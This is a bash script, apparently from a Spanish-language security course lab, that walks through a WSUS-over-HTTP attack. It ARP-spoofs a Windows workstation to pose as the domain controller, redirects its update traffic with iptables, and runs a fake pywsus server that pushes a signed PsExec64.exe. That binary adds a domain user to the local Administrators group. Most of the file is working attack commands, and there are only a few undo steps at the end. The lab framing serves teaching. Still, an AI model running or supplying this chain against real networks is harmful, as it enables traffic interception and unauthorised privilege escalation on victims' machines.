#!/usr/bin/env bash
# run-attack.sh  (Kali) -- pasos C, D y F del ejercicio WSUS por HTTP (Tema 4.4).
# Uso: ./run-attack.sh <IP_WS01> <IP_KALI>
WS01="${1:?IP de WS01}"; KALI="${2:?IP de Kali}"; DC=10.0.2.5; IF="${IFACE:-eth0}"
W="${PYWSUS:-$HOME/lab-44/pywsus}"
# --- comun a los scripts de Kali: ensena cada comando y pide Intro antes de ejecutarlo ---
paso() {  # paso <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    \$ $3"
  read -rp "    Intro para ejecutarlo, s para saltarlo, Ctrl+C para salir: " r
  [ "$r" = "s" ] || eval "$3"
}
otra_terminal() {  # otra_terminal <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    En OTRA terminal, y dejalo corriendo:"; echo "    \$ $3"
  read -rp "    Intro cuando este escuchando: " _
}
deshacer() {
  echo; echo "[F] Dejarlo como estaba en Kali"
  sudo pkill -f "arpspoof -i $IF -t $WS01" 2>/dev/null
  sudo iptables -t nat -F; sudo sysctl -w net.ipv4.ip_forward=0
}
trap deshacer EXIT
if [ ! -d "$W" ]; then
  paso C "Preparar pywsus y PsExec64.exe" \
    "git clone https://github.com/GoSecure/pywsus '$W' && cd '$W' && python3 -m venv venv && . venv/bin/activate && pip install -r requirements.txt && wget https://live.sysinternals.com/PsExec64.exe; cd - >/dev/null"
fi
paso D1 "Reenviar el trafico (si no, WS01 se queda sin red)" "sudo sysctl -w net.ipv4.ip_forward=1"
paso D2 "ARP spoofing: decir a WS01 que el DC ($DC) somos nosotros (en segundo plano)" \
  "sudo arpspoof -i $IF -t $WS01 $DC >/dev/null 2>&1 &"
paso D3 "Lo que vaya de WS01 al 8530 del DC, a nuestro 8530" \
  "sudo iptables -t nat -A PREROUTING -p tcp -s $WS01 -d $DC --dport 8530 -j REDIRECT --to-ports 8530"
echo; echo "[D4] WSUS falso: ofrece PsExec64.exe (firmado por Microsoft) con nuestros argumentos."
echo "     [E] Ahora en WS01: Buscar actualizaciones. Cuando veas 'GET .../PsExec64.exe 200', Ctrl+C."
paso D4 "pywsus" \
  "cd '$W' && . venv/bin/activate && python3 pywsus.py -H $KALI -p 8530 -e PsExec64.exe -c '-accepteula -s cmd /c \"net localgroup Administradores CORP\\empleado1 /add\"'"
echo "[R] En DC01: cleanup.ps1. En WS01 (administrador): net localgroup Administradores CORP\\empleado1 /del ; gpupdate /force"
